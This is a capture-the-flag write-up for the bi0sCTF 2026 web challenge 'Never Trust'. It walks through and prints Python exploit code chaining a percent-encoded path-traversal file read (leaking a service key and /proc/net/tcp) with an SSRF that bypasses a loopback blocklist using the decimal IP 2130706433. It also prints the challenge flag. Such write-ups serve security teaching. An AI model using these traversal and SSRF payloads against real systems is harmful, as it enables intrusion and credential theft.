# Never Trust

**Event:** bi0sCTF 2026
**Category:** Web
**Flag:** `bi0sCTF{S88DHAdCzIVG0uX3xz4ULg==}`

---

## Summary

The handout is two services wired together. A public "gateway" pretends to be a Jira
ticket lookup: you hand it a site URL and a personal access token, and it fetches
`<your-url>/rest/api/2/myself` on your behalf. The second service is internal — it binds
`127.0.0.1` on a random port, holds the flag on stdin, and does nothing until you ask it
for the audit export.

Two bugs carry the whole chain. The static-asset route `GET /assets?name=` blocks path
traversal by searching the *raw* query string for the literal `..`, then decodes that same
query with `parse_qs` and passes the decoded value to `os.path.join`/`normpath`. Checking
the encoded form while using the decoded form is an arbitrary file read, and that leaks the
internal service key, the admin path prefix, and (through `/proc/net/tcp`) the internal
port. The SSRF route blocks `localhost`/`127`/private ranges by substring, then builds the
upstream URL as `url.rstrip("/") + "/rest/api/2/myself"`. Both the blocklist and the forced
suffix fall over: `127.0.0.1` written as the decimal integer `2130706433` matches no
blocked substring, and appending `?` to the supplied URL pushes the forced
`/rest/api/2/myself` out of the path and into the query string. With the stolen service key
I ask the internal service for an export, redeem the one-time ticket, and read the flag.

## Recon

The zip has four files worth reading: `challenge/app.py` (the gateway),
`challenge/internal.py` (the service with the flag), `challenge/themes/amazhip.json` (it
just names the two request headers — `X-Amazhip-Url` and `X-Amazhip-Token`), and
`challenge/start.sh`. `index.html` confirms the browser posts to `/api/query` with those
two headers, so the front end adds nothing I can't do with curl.

`start.sh` is the one that shapes the whole attack, because it shows what lands on disk
before either server starts:

```sh
_flag="$FLAG"
unset FLAG GZCTF_FLAG
if [ -z "$SERVICE_KEY" ]; then
  SERVICE_KEY="ops-$(head -c 3 /dev/urandom | od -An -tx1 | tr -d ' \n')"
fi
if [ -z "$ADMIN_PREFIX" ]; then
  ADMIN_PREFIX="/ops/v2/$(head -c 4 /dev/urandom | od -An -tx1 | tr -d ' \n')"
fi
export SERVICE_KEY ADMIN_PREFIX
mkdir -p runtime
printf '{"service_key": "%s", "admin_prefix": "%s"}\n' "$SERVICE_KEY" "$ADMIN_PREFIX" > runtime/ops.json
printf '%s' "$_flag" | python3 internal.py &
unset _flag
exec python3 app.py
```

The flag is piped into `internal.py` on stdin and never written to a file; `FLAG` is unset
before either process is spawned, so it is not in the environment either. The only route to
the flag is the internal HTTP service. But the service key and the admin path prefix *are*
on disk in `runtime/ops.json`, and `internal.py` checks nothing on the admin path except
that key.

`internal.py` is small and worth quoting, because it defines exactly what I have to reach:

```python
EXPORT_PATH = f"{ADMIN_PREFIX}/audit/export"
DOWNLOAD_PATH = f"{ADMIN_PREFIX}/audit/download"
PORT = int(os.environ.get("INTERNAL_PORT", random.randint(9000, 9999)))
...
if path == EXPORT_PATH:
    token = auth[len("Bearer "):] if auth.startswith("Bearer ") else ""
    if token != SERVICE_KEY:
        return self.send_json(401, {"error": "service key required"})
    ticket = secrets.token_hex(8)
    _tickets.add(ticket)
    return self.send_json(200, {"export": "audit-2026-11",
                                "download": f"{DOWNLOAD_PATH}?ticket={ticket}"})

if path == DOWNLOAD_PATH:
    ticket = query.get("ticket", [""])[0]
    valid = ticket in _tickets
    _tickets.discard(ticket)          # one-time
    if not valid:
        return self.send_json(403, {"error": "invalid or used ticket"})
    return self.send_json(200, {"export": "audit-2026-11", "flag": FLAG})
```

So the plan writes itself once you have an arbitrary file read: get `runtime/ops.json`, get
the internal port, and drive the two admin paths over the SSRF.

## The vulnerability

### 1. Check-the-encoded-form, use-the-decoded-form traversal

```python
def send_asset(self):
    raw_query = urlparse(self.path).query
    if ".." in raw_query:
        return self.send_json(400, {"error": "bad asset name"})
    name = parse_qs(raw_query).get("name", [""])[0]
    full = os.path.normpath(os.path.join(ASSETS_DIR, name))
    if not os.path.isfile(full):
        return self.send_json(404, {"error": "asset not found"})
    with open(full, "rb") as fh:
        body = fh.read(8192)
```

The guard reads the query string as it arrived, still percent-encoded. The value that is
actually used, `name`, has already been through `parse_qs`, which turns `%2e%2e%2f` into
`../`. The validator and the consumer disagree about what the string means, and that
disagreement is the bug: the check never sees a dot and the filesystem call does.
`os.path.normpath` is not a confinement mechanism; it only collapses the `..` so the join
resolves to a path outside `ASSETS_DIR`. One request is enough to read any file the process
can read, up to 8 KB.

### 2. SSRF: substring blocklist and a forced path suffix

```python
BLOCKLIST = ("localhost", "127", "0.0.0.0", "::1", "169.254", "10.", "192.168.", "172.16.")

def host_is_blocked(host: str) -> bool:
    h = host.lower()
    return any(item in h for item in BLOCKLIST)
...
if parsed.scheme not in ("http", "https") or not parsed.hostname:
    return self.send_json(400, {...})
if host_is_blocked(parsed.hostname):
    return self.send_json(403, {"error": f"host '{parsed.hostname}' is blocked"})
target = url.rstrip("/") + "/rest/api/2/myself"
req = urllib.request.Request(target, headers={"Authorization": f"Bearer {token}"})
```

Two independent weaknesses. The blocklist is a substring test on the *hostname string*, so
it can only stop the spellings someone thought of. It has no entry for a decimal integer
IP: `2130706433` is `127.0.0.1`, glibc's name resolution accepts it, and the literal text
contains none of the blocked substrings. The second weakness is the unconditional
`+ "/rest/api/2/myself"`. A plain path is fetched with that suffix tacked on, so I can't
reach `/ops/v2/<prefix>/audit/export` with a clean path — it would be requested as
`.../audit/export/rest/api/2/myself`. Appending `?` to the URL fixes that: `url.rstrip("/")`
leaves the trailing `?` untouched, and the forced suffix ends up as the query string
`?/rest/api/2/myself`, which `internal.py` ignores. The path survives intact.

The gateway also returns the upstream body in its JSON (`upstream_body`), so this is a read
SSRF, not a blind one; whatever the internal service answers, I read it directly.

## The exploit

The whole chain is in `work/exploit.py`. The four pieces:

**Read a file.** Repeat the encoded traversal and encode the target path:

```python
def read_file(gateway, path, depth=9):
    enc = ("%2e%2e%2f" * depth) + urllib.parse.quote(path.lstrip("/"), safe="")
    _, body = http_get(f"{gateway}/assets?name={enc}")
    return body
```

`ops.json` sits two directories above `web/assets`, so `depth=2` reaches it:

```python
ops = read_file(gateway, "runtime/ops.json", depth=2)
j = json.loads(ops)
service_key  = j["service_key"]          # ops-<6 hex>
admin_prefix = j["admin_prefix"].rstrip("/")   # /ops/v2/<8 hex>
```

**Find the internal port.** The internal service binds a random port on loopback, so its
port is not `8000`. `/proc/net/tcp` gives it up:

```python
def find_internal_port(gateway):
    txt = read_file(gateway, "proc/net/tcp")
    ports = set()
    for line in txt.splitlines()[1:]:
        m = re.match(r"\s*\d+:\s*([0-9A-Fa-f]{8}):([0-9A-Fa-f]{4})\s+\S+\s+0A", line)
        if not m:
            continue
        addr, port = m.group(1), int(m.group(2), 16)
        if addr == "0100007F":          # 127.0.0.1, little-endian hex
            ports.add(port)
    return ports
```

`0A` is the LISTEN state and `0100007F` is `127.0.0.1` as /proc renders it. I drop the
gateway's own port from the set, and if the parse comes back empty I fall back to sweeping
9000–9999 and keeping whichever port answers with a ticket.

**Drive the SSRF.** The URL uses the decimal loopback and the trailing `?`:

```python
LOOPBACK_DEC = "2130706433"   # 127.0.0.1 without the literal string

def ssrf(gateway, path, query="", token=""):
    url = f"http://{LOOPBACK_DEC}:{INTPORT}{path}"
    url += ("?" + query) if query else "?"   # push the forced suffix into the query
    _, body = http_get(gateway + "/api/query", {"X-Amazhip-Url": url, "X-Amazhip-Token": token})
    return json.loads(body)
```

**Get the ticket, redeem it.** The export call carries the stolen key as a Bearer token and
returns a download URL containing a one-time ticket; I pull the ticket out and call the
download path, ending the query with `&` so the gateway's forced suffix becomes a
valueless parameter instead of eating the ticket value:

```python
r = ssrf(gateway, f"{admin_prefix}/audit/export", token=service_key)
ticket = re.search(r"/audit/download\?ticket=([0-9a-fA-F]+)", r["upstream_body"]).group(1)

r = ssrf(gateway, f"{admin_prefix}/audit/download",
         query=f"ticket={ticket}&", token=service_key)
flag = re.search(r"bi0sctf\{[^}]+\}", r["upstream_body"], re.I).group(0)
```

The download comes back as `{"export": "audit-2026-11", "flag": "bi0sCTF{...}"}`.

## Flag(s)

```
bi0sCTF{S88DHAdCzIVG0uX3xz4ULg==}
```

The value inside the braces is a base64-looking blob rather than a phrase, which fits an
"audit export" that carries a signed object; I did not need to interpret it, only read it
out of the JSON `flag` field.

## Notes / Pitfalls

- **`../` is rejected; `%2e%2e%2f` is not.** The guard scans the raw query, so the plain
  spelling gets a `400 bad asset name` and an encoded one sails through. This is the whole
  bug, and it looks like a working check right up until you encode the dots.
- **`127.0.0.1` and `localhost` are both blocked; `2130706433` is not.** The blocklist is
  plain substring matching with no decimal-IP normalisation, so the alternative spelling of
  the same address walks straight past it.
- **The forced `/rest/api/2/myself` suffix is the first thing that bit me.** My first SSRF
  attempt sent a bare `/ops/v2/<prefix>/audit/export` and got a 404 from the internal
  service, because the gateway had requested `.../audit/export/rest/api/2/myself`. You have
  to terminate the supplied URL with `?` so the suffix is demoted to a query string.
- **The ticket parameter needs the trailing `&`.** `internal.py` reads `ticket` with
  `parse_qs`. Without the `&`, the last parameter on the wire is
  `ticket=<t>/rest/api/2/myself` and the value is wrong; with it, the forced suffix becomes
  its own valueless parameter and `ticket` is exactly the hex string.
- The download ticket is one-time (`_tickets.discard(ticket)`), so a second call with the
  same ticket returns `403 invalid or used ticket` — read the export once.

## Artifacts in this folder

| Path | What |
|---|---|
| `work/exploit.py` | Full chain: traversal read, port discovery, SSRF export/download |
| `work/never_trust/challenge/app.py` | Public gateway (both bugs) |
| `work/never_trust/challenge/internal.py` | Internal flag service (audit export/download) |
| `work/never_trust/challenge/start.sh` | Writes `runtime/ops.json`; pipes flag on stdin |
| `work/never_trust/challenge/themes/amazhip.json` | Names the `X-Amazhip-*` headers |
| `challenge.json` | Platform metadata |
| `never_trust.zip` | Original handout |
